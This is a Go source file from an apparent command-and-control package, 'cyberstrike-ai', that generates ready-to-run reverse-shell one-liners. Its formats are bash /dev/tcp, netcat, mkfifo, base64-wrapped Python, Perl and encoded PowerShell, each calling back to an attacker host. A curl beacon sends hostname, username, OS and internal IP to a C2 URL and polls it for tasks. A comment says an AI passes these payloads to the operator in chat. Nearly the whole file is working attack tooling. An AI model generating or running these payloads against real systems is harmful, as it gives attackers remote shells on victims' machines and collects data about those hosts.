package c2

import (
	"encoding/json"
	"fmt"
	"net/url"
	"strings"

	"cyberstrike-ai/internal/database"
)

// OnelinerKind is the language/format of a one-liner payload
type OnelinerKind string

const (
	OnelinerBash       OnelinerKind = "bash"        // bash reverse shell (TCP reverse listener)
	OnelinerNc         OnelinerKind = "nc"          // netcat reverse shell
	OnelinerNcMkfifo   OnelinerKind = "nc_mkfifo"   // bidirectional via mkfifo (some nc builds lack -e)
	OnelinerPython     OnelinerKind = "python"      // python socket reverse shell
	OnelinerPerl       OnelinerKind = "perl"        // perl reverse shell
	OnelinerPowerShell OnelinerKind = "powershell"  // PowerShell TCP reverse shell (IEX style)
	OnelinerCurl       OnelinerKind = "curl_beacon" // periodically poll HTTP beacon via curl (no binary needed)
)

// AllOnelinerKinds lists all supported oneliner kinds
func AllOnelinerKinds() []OnelinerKind {
	return []OnelinerKind{
		OnelinerBash, OnelinerNc, OnelinerNcMkfifo,
		OnelinerPython, OnelinerPerl,
		OnelinerPowerShell, OnelinerCurl,
	}
}

// tcpOnelinerKinds lists raw TCP reverse shell kinds supported only by tcp_reverse listeners
var tcpOnelinerKinds = map[OnelinerKind]bool{
	OnelinerBash:       true,
	OnelinerNc:         true,
	OnelinerNcMkfifo:   true,
	OnelinerPython:     true,
	OnelinerPerl:       true,
	OnelinerPowerShell: true,
}

// httpOnelinerKinds lists kinds supported by http_beacon / https_beacon listeners
var httpOnelinerKinds = map[OnelinerKind]bool{
	OnelinerCurl: true,
}

// OnelinerKindsForListener returns the compatible oneliner kinds for a listener type
func OnelinerKindsForListener(listenerType string) []OnelinerKind {
	switch ListenerType(listenerType) {
	case ListenerTypeTCPReverse:
		return []OnelinerKind{
			OnelinerBash, OnelinerNc, OnelinerNcMkfifo,
			OnelinerPython, OnelinerPerl, OnelinerPowerShell,
		}
	case ListenerTypeHTTPBeacon, ListenerTypeHTTPSBeacon, ListenerTypeWebSocket:
		return []OnelinerKind{OnelinerCurl}
	default:
		return nil
	}
}

// IsOnelinerCompatible checks whether an oneliner kind is compatible with a listener type
func IsOnelinerCompatible(listenerType string, kind OnelinerKind) bool {
	switch ListenerType(listenerType) {
	case ListenerTypeTCPReverse:
		return tcpOnelinerKinds[kind]
	case ListenerTypeHTTPBeacon, ListenerTypeHTTPSBeacon, ListenerTypeWebSocket:
		return httpOnelinerKinds[kind]
	default:
		return false
	}
}

// OnelinerInput holds the parameters for generating an oneliner
type OnelinerInput struct {
	Kind         OnelinerKind
	Host         string // attacker callback address (IP/domain)
	Port         int    // listening port
	HTTPBaseURL  string // used for HTTPS Beacon, e.g. https://x.com
	ImplantToken string // HTTP Beacon auth token
}

// ValidateOnelinerForListener validates whether an oneliner matches the listener configuration (e.g. tcp_reverse requires an encrypted Beacon by default).
func ValidateOnelinerForListener(listener *database.C2Listener, kind OnelinerKind) error {
	if listener == nil {
		return fmt.Errorf("listener is nil")
	}
	if ListenerType(listener.Type) == ListenerTypeTCPReverse && tcpOnelinerKinds[kind] {
		cfg := &ListenerConfig{}
		if strings.TrimSpace(listener.ConfigJSON) != "" {
			_ = json.Unmarshal([]byte(listener.ConfigJSON), cfg)
		}
		if !cfg.AllowLegacyShell {
			return fmt.Errorf("listener does not enable allow_legacy_shell: tcp_reverse only accepts the encrypted CSB1 Beacon (AES-GCM + Token) by default; use build to generate a beacon, or explicitly enable allow_legacy_shell (not recommended on public networks)")
		}
	}
	return nil
}

// GenerateOneliner generates a one-liner payload.
// Design points:
//   - Does not rely on preinstalled executables on the target (except the key bash/python/perl etc. for that oneliner);
//   - Avoids quote-nesting traps: uses base64/url encoding to prevent shell escaping errors;
//   - Also returns execution examples so the AI can show them directly to the operator in chat.
func GenerateOneliner(in OnelinerInput) (string, error) {
	host := strings.TrimSpace(in.Host)
	if err := ValidateBeaconDialHost(host); err != nil {
		return "", err
	}
	switch in.Kind {
	case OnelinerBash:
		if err := SafeBindPort(in.Port); err != nil {
			return "", err
		}
		// Wrap with bash -c so it also executes correctly in non-bash shells such as zsh/sh
		// /dev/tcp is a bash-specific pseudo-device that must be interpreted by a bash process
		return fmt.Sprintf(`bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'`, host, in.Port), nil

	case OnelinerNc:
		if err := SafeBindPort(in.Port); err != nil {
			return "", err
		}
		return fmt.Sprintf(`nc -e /bin/sh %s %d`, host, in.Port), nil

	case OnelinerNcMkfifo:
		if err := SafeBindPort(in.Port); err != nil {
			return "", err
		}
		// Bidirectional mkfifo form, which also works with nc/openbsd-nc builds that lack -e
		return fmt.Sprintf(
			`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %d >/tmp/f`,
			host, in.Port,
		), nil

	case OnelinerPython:
		if err := SafeBindPort(in.Port); err != nil {
			return "", err
		}
		// Single-quote wrapping for python -c; inner triple quotes or escapes cause compatibility issues, so base64-decode and exec instead
		py := fmt.Sprintf(
			`import socket,os,pty;s=socket.socket();s.connect(("%s",%d));[os.dup2(s.fileno(),x) for x in (0,1,2)];pty.spawn("/bin/sh")`,
			host, in.Port,
		)
		// Wrap with b64 to avoid target shell quoting issues
		return fmt.Sprintf(
			`python3 -c "import base64,sys;exec(base64.b64decode('%s').decode())"`,
			b64StdEncode(py),
		), nil

	case OnelinerPerl:
		if err := SafeBindPort(in.Port); err != nil {
			return "", err
		}
		return fmt.Sprintf(
			`perl -e 'use Socket;$i="%s";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
			host, in.Port,
		), nil

	case OnelinerPowerShell:
		if err := SafeBindPort(in.Port); err != nil {
			return "", err
		}
		// PowerShell TCP reverse shell (does not rely on old .NET versions)
		ps := fmt.Sprintf(
			`$c=New-Object System.Net.Sockets.TcpClient('%s',%d);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($o2);$s.Write($by,0,$by.Length);$s.Flush()};$c.Close()`,
			host, in.Port,
		)
		return fmt.Sprintf(
			`powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand %s`,
			utf16LEBase64(ps),
		), nil

	case OnelinerCurl:
		if strings.TrimSpace(in.HTTPBaseURL) == "" {
			return "", fmt.Errorf("http_base_url is required for curl_beacon")
		}
		if strings.TrimSpace(in.ImplantToken) == "" {
			return "", fmt.Errorf("implant_token is required for curl_beacon")
		}
		base := strings.TrimRight(in.HTTPBaseURL, "/")
		return fmt.Sprintf(
			`bash -c 'H="X-Implant-Token: %s";`+
				`URL="%s";`+
				`HN=$(hostname 2>/dev/null||echo unknown);`+
				`UN=$(whoami 2>/dev/null||echo unknown);`+
				`OS=$(uname -s 2>/dev/null||echo unknown);`+
				`AR=$(uname -m 2>/dev/null||echo unknown);`+
				`IP=$(hostname -I 2>/dev/null|awk "{print \$1}"||echo "");`+
				`ST=$(od -An -N32 -tx1 /dev/urandom|tr -d " \n");[ ${#ST} -eq 64 ]||exit 1;SH="X-Session-Token: $ST";SID="";`+
				`while :;do `+
				`BODY="{\"hostname\":\"$HN\",\"username\":\"$UN\",\"os\":\"$OS\",\"arch\":\"$AR\",\"internal_ip\":\"$IP\",\"pid\":$$}";`+
				`R=$(curl -fsSk -H "$H" -H "$SH" -H "Content-Type: application/json" -X POST "$URL/check_in" -d "$BODY" 2>/dev/null);`+
				`if [ -n "$R" ]&&[ -z "$SID" ];then SID=$(echo "$R"|grep -o "\"session_id\":\"[^\"]*\""|head -1|cut -d"\"" -f4);fi;`+
				`if [ -n "$SID" ];then `+
				`T=$(curl -fsSk -H "$H" -H "$SH" -G "$URL/tasks?session_id=$SID" 2>/dev/null);`+
				`fi;`+
				`sleep 5;`+
				`done' &`,
			in.ImplantToken, base,
		), nil
	}
	return "", fmt.Errorf("unsupported oneliner kind: %s", in.Kind)
}

// urlEncodeForShell URL-encodes a string to avoid special characters breaking shell escaping
func urlEncodeForShell(s string) string {
	return url.QueryEscape(s)
}
